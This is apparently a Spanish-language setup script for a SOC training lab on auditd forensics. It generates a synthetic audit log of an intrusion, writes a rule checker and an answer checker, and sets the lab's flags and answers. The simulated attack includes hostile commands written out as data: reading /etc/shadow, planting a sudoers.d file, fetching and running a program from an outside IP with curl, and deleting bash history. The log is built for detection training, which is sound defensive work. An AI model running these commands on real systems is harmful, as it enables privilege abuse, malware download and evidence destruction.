systemctl disable --now auditd >/dev/null 2>&1 || true      # solo queremos sus herramientas, no el servicio
mkdir -p /var/log/audit; chmod o+rx /etc/audit /var/log/audit 2>/dev/null; chmod 644 /etc/audit/auditd.conf 2>/dev/null                 # para que aureport/ausearch no se quejen sin sudo
IP_ATACANTE="102.129.$(numero red 140 160).$(numero ip 2 250)"
IP_DESCARGA="185.244.$(numero red2 25 31).$(numero ip2 2 250)"
VICTIMAS=(apolanco rguzman ldelarosa)
NV="$(numero victima 0 2)"; VICTIMA="${VICTIMAS[$NV]}"; UID_V=$((1003 + NV))
ARCHIVOS=(90-soporte 99-temporal 50-mantenimiento 85-respaldo)
ARCH="${ARCHIVOS[$(numero archivo 0 3)]}"
PROGS=(.X11-unix2/kworkerd .cache/dbus-launch .font-unix/systemd-udev .ICE/rsync-agent)
PROG="/tmp/${PROGS[$(numero prog 0 3)]}"
FLAG_INFO="$(bandera auid_no_miente)"
FLAG_REGLA="$(bandera reglas_auditd)"
mkdir -p "$LAB/evidencias/cibao-erp01"
caso <<PY
import random
r = random.Random(SEMILLA + LECCION)
c = Caso(atras=3 * 3600)
CLI, H, ATK, DESC = "dist-cibao", "cibao-erp01", "$IP_ATACANTE", "$IP_DESCARGA"
V, UV, ARCH, PROG = "$VICTIMA", $UID_V, "/etc/sudoers.d/$ARCH", "$PROG"
U = {1000: "fcastillo", 1002: "mreyes", 1003: "apolanco", 1004: "rguzman", 1005: "ldelarosa", 33: "www-data", 104: "syslog"}
a = Audit(c, H, CLI, U)
SH = ("/etc/shadow", "NORMAL", "0100640", 0, "shadow")
def humano(seg, uid, ses, argv, cwd, key="root-por-humano", rutas=None, euid=0, exe=None):
    exe = exe or (argv[0] if argv[0].startswith("/") else f"/usr/bin/{argv[0]}")
    return a.syscall(seg, "execve", exe, uid, euid, euid, ses=ses, key=key, argv=argv, cwd=cwd,
                     rutas=rutas or [(exe, "NORMAL", "0100755", 0, "root"), ("/lib64/ld-linux-x86-64.so.2", "NORMAL", "0100755", 0, "root")])
# --- Lo normal: el administrador trabaja con sudo, una empleada cambia su contraseña
a.ssh_login(600, 1000, "10.40.0.35", 11)
for k, argv in enumerate([["apt", "update"], ["apt", "list", "--upgradable"], ["systemctl", "restart", "nginx"], ["tail", "-n", "100", "/var/log/nginx/error.log"],
                          ["usermod", "-aG", "www-data", "mreyes"], ["df", "-h"], ["systemctl", "status", "postgresql"]]):
    s = 660 + k * 75
    a.sudo(s, 1000, 11, argv, "/home/fcastillo")
    exe = "/usr/sbin/usermod" if argv[0] == "usermod" else None
    humano(s, 1000, 11, argv, "/home/fcastillo", exe=exe)
    if argv[0] == "usermod":
        a.syscall(s, "openat", "/usr/sbin/usermod", 1000, 0, ses=11, key="identidad", rutas=[("/etc/group", "NORMAL", "0100644", 0, "root")], argv=argv, cwd="/home/fcastillo")
a.ssh_login(2400, 1002, "10.40.0.22", 14)
a.syscall(2460, "openat", "/usr/bin/passwd", 1002, 1002, 0, ses=14, key="identidad", rutas=[("/etc/nshadow", "CREATE", "0100640", 0, "shadow")], argv=["passwd"], cwd="/home/mreyes")
a.syscall(2460, "renameat2", "/usr/bin/passwd", 1002, 1002, 0, ses=14, key="identidad", salida=0, rutas=[("/etc/", "PARENT", "040755", 0, "root"), ("/etc/nshadow", "DELETE", "0100640", 0, "shadow"), ("/etc/shadow", "CREATE", "0100640", 0, "shadow")], argv=["passwd"], cwd="/home/mreyes")
# --- El ataque: la cuenta de V entra desde fuera y se hace root
T = 4800; S = 17
a.ssh_login(T, UV, ATK, S)
a.sudo(T + 20, UV, S, ["-i"], f"/home/{V}")
humano(T + 22, UV, S, ["id"], "/root")
humano(T + 30, UV, S, ["cat", "/etc/shadow"], "/root", rutas=[("/usr/bin/cat", "NORMAL", "0100755", 0, "root"), ("/lib64/ld-linux-x86-64.so.2", "NORMAL", "0100755", 0, "root")])
a.syscall(T + 75, "openat", "/usr/bin/bash", UV, 0, ses=S, key="privilegios", argv=["-bash"], cwd="/root", comm="bash",
          rutas=[("/etc/sudoers.d/", "PARENT", "040750", 0, "root"), (ARCH, "CREATE", "0100644", 0, "root")])
humano(T + 82, UV, S, ["chmod", "440", ARCH], "/root")
a.syscall(T + 82, "fchmodat", "/usr/bin/chmod", UV, 0, ses=S, key="privilegios", salida=0, a2="120", argv=["chmod", "440", ARCH], cwd="/root", rutas=[(ARCH, "NORMAL", "0100644", 0, "root")])
humano(T + 140, UV, S, ["curl", "-s", "-o", PROG, f"http://{DESC}/k"], "/root")
humano(T + 150, UV, S, ["chmod", "+x", PROG], "/root")
humano(T + 155, UV, S, [PROG], "/root", exe=PROG, rutas=[(PROG, "NORMAL", "0100755", 0, "root"), ("/lib64/ld-linux-x86-64.so.2", "NORMAL", "0100755", 0, "root")])
humano(T + 160, UV, S, ["rm", "-f", f"/home/{V}/.bash_history"], "/root")
# --- Por la tarde, el administrador otra vez (los números de evento de auditd van en orden de tiempo)
a.ssh_login(6900, 1000, "10.40.0.35", 19)
for k, argv in enumerate([["journalctl", "-u", "nginx", "--since", "today"], ["systemctl", "reload", "nginx"]]):
    a.sudo(6960 + k * 90, 1000, 19, argv, "/home/fcastillo"); humano(6960 + k * 90, 1000, 19, argv, "/home/fcastillo")
respuesta("IP", ATK)
respuesta("USUARIO", V)
respuesta("ARCHIVO", ARCH, ARCH.rsplit("/", 1)[1])
respuesta("PROGRAMA", PROG)
PY
cat > "$LAB/evidencias/cibao-erp01/audit.rules" <<'TXT'
## /etc/audit/rules.d/cibao.rules · las reglas de auditd que tenía cibao-erp01
-D
-b 8192
-f 1
## Cambios en cuentas y grupos
-w /etc/passwd -p wa -k identidad
-w /etc/group -p wa -k identidad
-w /etc/shadow -p wa -k identidad
## Quién se da privilegios
-w /etc/sudoers -p wa -k privilegios
-w /etc/sudoers.d/ -p wa -k privilegios
## Todo lo que ejecuta como root una persona que inició sesión
-a always,exit -F arch=b64 -S execve -F euid=0 -F auid>=1000 -F auid!=unset -k root-por-humano
TXT
cat > /usr/local/bin/comprobar-2-2 <<PY
#!/usr/bin/env python3
# comprobar-2-2 · lee tus reglas de auditd (~/labs/2-2/reglas.rules) y las prueba contra lo que pasó en
# cibao-erp01 (el ataque) y contra lo que pasa todos los días (el ruido). Es un simulador: no cambia nada
# del sistema. Entiende -w … -p … -k …  y  -a always|never,exit -F arch=b64 [-S …] -F campo<op>valor … -k …
import os, re, sys
ARCHIVO = os.path.expanduser("$LAB/reglas.rules"); FLAG = "$FLAG_REGLA"; PROG = "$PROG"
UNSET = 4294967295
def ev(nombre, llamada, ruta, perm, auid, uid, euid, exe):
    return dict(nombre=nombre, syscall=llamada, path=ruta, perm=set(perm), auid=auid, uid=uid, euid=euid, exe=exe)
ATAQUE = [
  ev("cat /etc/shadow tras «sudo -i» (auid=1004, uid=root)", "openat", "/etc/shadow", "r", 1004, 0, 0, "/usr/bin/cat"),
  ev("python3 leyendo /etc/shadow (auid=1004, uid=root)", "openat", "/etc/shadow", "r", 1004, 0, 0, "/usr/bin/python3.12"),
  ev(f"ejecutar {PROG} (auid=1004, uid=root)", "execve", PROG, "x", 1004, 0, 0, PROG),
  ev("ejecutar /tmp/actualiza.sh desde la web (www-data, sin sesión: auid=unset)", "execve", "/tmp/actualiza.sh", "x", UNSET, 33, 33, "/tmp/actualiza.sh"),
]
NORMAL = [
  ev("sshd leyendo /etc/shadow para validar una contraseña (auid=unset)", "openat", "/etc/shadow", "r", UNSET, 0, 0, "/usr/sbin/sshd"),
  ev("unix_chkpwd leyendo /etc/shadow (auid=unset)", "openat", "/etc/shadow", "r", UNSET, 0, 0, "/usr/sbin/unix_chkpwd"),
  ev("cron leyendo /etc/shadow para revisar la cuenta (auid=unset)", "openat", "/etc/shadow", "r", UNSET, 0, 0, "/usr/sbin/cron"),
  ev("el administrador mira los permisos: ls -l /etc/shadow (stat, no lo abre)", "newfstatat", "/etc/shadow", "", 1000, 0, 0, "/usr/bin/ls"),
  ev("el administrador lee /etc/hosts", "openat", "/etc/hosts", "r", 1000, 1000, 1000, "/usr/bin/cat"),
  ev("apt escribe un archivo temporal en /tmp", "openat", "/tmp/apt.conf.Xk2s9", "w", 1000, 0, 0, "/usr/bin/apt-get"),
  ev("ls ejecutado estando en /tmp (el programa está en /usr/bin)", "execve", "/usr/bin/ls", "x", 1000, 1000, 1000, "/usr/bin/ls"),
  ev("un servicio ejecuta /usr/bin/gzip", "execve", "/usr/bin/gzip", "x", UNSET, 0, 0, "/usr/bin/gzip"),
]
def num(v):
    v = v.strip().lower()
    if v in ("unset", "-1", "4294967295"): return UNSET
    if not re.fullmatch(r"\d+", v): raise ValueError(f"«{v}» no es un número de usuario (usa números: 0, 1000, unset)")
    return int(v)
def compara(a, op, b):
    return {"=": a == b, "!=": a != b, ">=": a >= b, "<=": a <= b, ">": a > b, "<": a < b, "&": bool(a & b)}[op]
def leer():
    try: lineas = open(ARCHIVO).read().splitlines()
    except FileNotFoundError: print("✘ No encuentro", ARCHIVO); sys.exit(1)
    reglas = []
    for n, l in enumerate(lineas, 1):
        l = l.split("#")[0].strip()
        if not l or l in ("-D",) or re.match(r"^-(b|f|e|r|i|c|--backlog_wait_time)\b", l): continue
        t = l.split(); rg = {"n": n, "texto": l, "campos": [], "syscalls": None, "perm": None, "key": None}
        try:
            i = 0
            while i < len(t):
                o = t[i]; v = t[i + 1] if i + 1 < len(t) else None
                if o == "-w": rg["tipo"] = "watch"; rg["ruta"] = v; i += 2
                elif o == "-p": rg["perm"] = set(v); i += 2
                elif o == "-k": rg["key"] = v; i += 2
                elif o in ("-a", "-A"):
                    acc = set(v.split(","))
                    if "exit" not in acc: raise ValueError("solo se usa la lista exit: -a always,exit")
                    rg["tipo"] = "syscall"; rg["accion"] = "never" if "never" in acc else "always"; i += 2
                elif o == "-S":
                    rg["syscalls"] = (rg["syscalls"] or set()) | set(v.split(",")); i += 2
                elif o == "-F":
                    m = re.fullmatch(r"([a-z_]+)(!=|>=|<=|=|>|<|&)(.+)", v or "")
                    if not m: raise ValueError(f"no entiendo «-F {v}»")
                    rg["campos"].append(m.groups()); i += 2
                else: raise ValueError(f"no entiendo «{o}»")
            if "tipo" not in rg: raise ValueError("cada regla empieza por -w (vigilar un archivo) o -a (llamadas al sistema)")
            for c, op, val in rg["campos"]:
                if c == "key": rg["key"] = val
                elif c == "arch" and val not in ("b64", "b32"): raise ValueError("arch=b64 o arch=b32")
                elif c in ("auid", "uid", "euid", "gid"): num(val)
                elif c not in ("arch", "path", "dir", "perm", "exe", "success", "key"): raise ValueError(f"el campo «{c}» no lo usa este laboratorio")
            if rg["tipo"] == "syscall" and rg["syscalls"] and not any(c == "arch" for c, _, _ in rg["campos"]):
                raise ValueError("con -S, auditctl exige -F arch=b64 (si no, avisa y la regla queda ambigua)")
            if rg["tipo"] == "watch" and rg["campos"]: raise ValueError("una regla -w no lleva -F: usa -a always,exit si necesitas filtrar por usuario")
        except (ValueError, IndexError) as e:
            print(f"✘ Línea {n}: {l}\n   {e}"); sys.exit(1)
        reglas.append(rg)
    return reglas
def coincide(rg, e):
    if rg["tipo"] == "watch":
        ruta = rg["ruta"].rstrip("/") or "/"
        dentro = e["path"] == ruta or e["path"].startswith(ruta + "/")
        return dentro and bool(e["perm"] & (rg["perm"] or set("rwxa")))
    if rg["syscalls"] and "all" not in rg["syscalls"] and e["syscall"] not in rg["syscalls"]: return False
    for c, op, val in rg["campos"]:
        if c == "arch":
            if val != "b64": return False
        elif c == "path":
            if (e["path"] == val) != (op == "="): return False
        elif c == "dir":
            d = val.rstrip("/"); dentro = e["path"].startswith(d + "/")
            if dentro != (op == "="): return False
        elif c == "perm":
            if not (e["perm"] & set(val)): return False
        elif c == "exe":
            if (e["exe"] == val) != (op == "="): return False
        elif c == "success": pass
        elif c in ("auid", "uid", "euid"):
            if not compara(e[c], op, num(val)): return False
    return True
def decide(reglas, e):
    """auditd: la primera regla que coincide decide (always registra, never descarta)."""
    for rg in reglas:
        if coincide(rg, e):
            if rg.get("accion") == "never": return None
            return rg
    return None
reglas = leer()
if not reglas: print(f"✘ {ARCHIVO} no tiene reglas todavía."); sys.exit(1)
print(f"Leí {len(reglas)} regla(s) de {ARCHIVO}\n")
fallos = 0
sin_llave = [rg for rg in reglas if not rg["key"] and rg.get("accion") != "never"]
if sin_llave:
    fallos += 1; print(f"✘ La regla de la línea {sin_llave[0]['n']} no tiene llave (-k): sin llave no la encuentras luego con ausearch -k")
print("El ataque:")
for e in ATAQUE:
    rg = decide(reglas, e)
    if rg: print(f"  \033[1;32m✔\033[0m {e['nombre']}  →  llave {rg['key']}")
    else: fallos += 1; print(f"  \033[1;31m✘\033[0m {e['nombre']}  →  no lo registra ninguna regla")
print("El día a día (no debe registrarse):")
for e in NORMAL:
    rg = decide(reglas, e)
    if rg: fallos += 1; print(f"  \033[1;31m✘\033[0m {e['nombre']}  →  lo registra la línea {rg['n']}: ruido")
    else: print(f"  \033[1;32m✔\033[0m {e['nombre']}")
print()
if fallos: print(f"Todavía hay {fallos} prueba(s) sin pasar. Ajusta las reglas y vuelve a ejecutar comprobar-2-2."); sys.exit(1)
print("\033[1;32m¡Eso es! Tus reglas ven el ataque y dejan en paz el día a día.\033[0m\nFlag de detección:", FLAG)
PY
chmod 755 /usr/local/bin/comprobar-2-2
comprobador_datos comprobar-informe-2-2 "$FLAG_INFO" informe.txt <<'PY'
revisa("IP", "La IP desde la que entró el atacante", "busca los inicios de sesión: aureport -if … -l -i  o  ausearch -if … -m USER_LOGIN -i")
revisa("USUARIO", "La persona (cuenta) que estaba detrás", "los comandos dicen uid=root: fíjate en el auid, que no cambia con sudo")
revisa("ARCHIVO", "El archivo que se dejó en /etc/sudoers.d/", "ausearch -if … -k privilegios -i  y mira los PATH con nametype=CREATE")
revisa("PROGRAMA", "El programa de /tmp que ejecutó (ruta completa)", "aureport -if … -x --summary te da la lista de ejecutables")
PY
cat > "$LAB/reglas.rules" <<'TXT'
## Tus reglas de auditd para cibao-erp01 (las líneas con # no cuentan). Cada regla con su llave (-k).
## Deben registrar:
##   1. Cualquier LECTURA de /etc/shadow hecha por una persona que inició sesión (aunque use sudo),
##      pero no las de los servicios del sistema (sshd, cron…), que lo leen a todas horas.
##   2. Cualquier programa que se EJECUTE desde dentro de /tmp, lo lance quien lo lance.
## Ejemplos de sintaxis:
##   -w /ruta/archivo -p wa -k llave
##   -a always,exit -F arch=b64 -S execve -F euid=0 -F auid>=1000 -F auid!=unset -k llave
TXT
cat > "$LAB/informe.txt" <<'TXT'
# Informe del caso cibao-erp01 · escribe cada dato después del signo =
IP: la IP desde la que entró el atacante =
USUARIO: la cuenta con la que inició sesión (la persona detrás de los comandos) =
ARCHIVO: el archivo que creó en /etc/sudoers.d/ =
PROGRAMA: la ruta completa del programa que ejecutó desde /tmp =
TXT
cat > "$LAB/mision.txt" <<TXT
Laboratorio 2.2 · Lo que auditd sí vio                       SOC Caribe · martes

La auditora de la Distribuidora El Cibao pregunta: «¿alguien se dio permisos de root esta semana?».
En ~/labs/2-2/evidencias/cibao-erp01/ tienes el audit.log del servidor y las reglas que tenía.

1. Lee las reglas:   cat ~/labs/2-2/evidencias/cibao-erp01/audit.rules      ¿qué vigila cada llave (-k)?
2. Resúmenes con aureport (-if lee un archivo en vez del registro del sistema; -i traduce números):
      cd ~/labs/2-2/evidencias/cibao-erp01
      aureport -if audit.log -k --summary -i      cuántos eventos tiene cada llave
      aureport -if audit.log -l -i                los inicios de sesión
      aureport -if audit.log -x --summary -i      los programas ejecutados
3. Búsquedas con ausearch:
      ausearch -if audit.log -k privilegios -i
      ausearch -if audit.log -k root-por-humano -i | less
   Ojo: verás uid=root en todo. ¿Quién era de verdad? El auid (el usuario con el que se entró) no cambia
   con sudo ni con su.
4. Completa ~/labs/2-2/informe.txt y ejecuta:   comprobar-informe-2-2

DETECCIÓN
5. Las reglas de cibao-erp01 no vigilan quién LEE /etc/shadow ni lo que se ejecuta desde /tmp.
   Escribe las tuyas en ~/labs/2-2/reglas.rules y ejecuta:   comprobar-2-2
   (lo prueba contra el ataque y contra el ruido de un día normal, sin tocar tu sistema)
TXT
del_alumno "$CASA/labs"
ok "Laboratorio 2.2 listo · Grafana: http://localhost:3000"
info "Empieza con: cat ~/labs/2-2/mision.txt"
